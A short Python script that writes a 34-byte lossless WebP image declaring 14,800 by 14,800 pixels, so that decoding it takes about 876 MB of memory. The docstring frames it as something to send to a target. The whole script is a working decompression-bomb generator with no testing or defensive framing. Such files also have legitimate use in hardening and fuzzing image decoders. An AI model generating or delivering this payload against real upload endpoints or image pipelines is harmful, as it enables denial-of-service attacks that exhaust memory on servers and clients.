"""huge-webp.py FILE: a lossless WebP (VP8L) of 14,800 by 14,800 pixels in one color. 34 bytes to send, about 876 MB to decode."""
import struct
import sys

SIDE = 14800


def solid_vp8l(width: int, height: int, r: int = 0x40, g: int = 0x80, b: int = 0xC0, a: int = 0xFF) -> bytes:
    bits = 0
    nbits = 0
    out = bytearray()

    def put(value: int, count: int) -> None:
        nonlocal bits, nbits
        bits |= (value & ((1 << count) - 1)) << nbits
        nbits += count
        while nbits >= 8:
            out.append(bits & 0xFF)
            bits >>= 8
            nbits -= 8

    def single_symbol(symbol: int) -> None:
        # Simple prefix code, 1 symbol, 8-bit value.
        put(1, 1)
        put(0, 1)
        put(1, 1)
        put(symbol, 8)

    put(0x2F, 8)  # VP8L signature
    put(width - 1, 14)
    put(height - 1, 14)
    put(0, 1)  # alpha_is_used
    put(0, 3)  # version_number
    put(0, 1)  # no transforms
    put(0, 1)  # no color cache
    put(0, 1)  # single prefix code group
    for symbol in (g, r, b, a, 0):
        single_symbol(symbol)
    if nbits:
        out.append(bits & 0xFF)

    pad = b"\x00" if len(out) % 2 else b""
    vp8l = b"VP8L" + struct.pack("<I", len(out)) + bytes(out) + pad
    return b"RIFF" + struct.pack("<I", 4 + len(vp8l)) + b"WEBP" + vp8l


with open(sys.argv[1], "wb") as file:
    file.write(solid_vp8l(SIDE, SIDE))
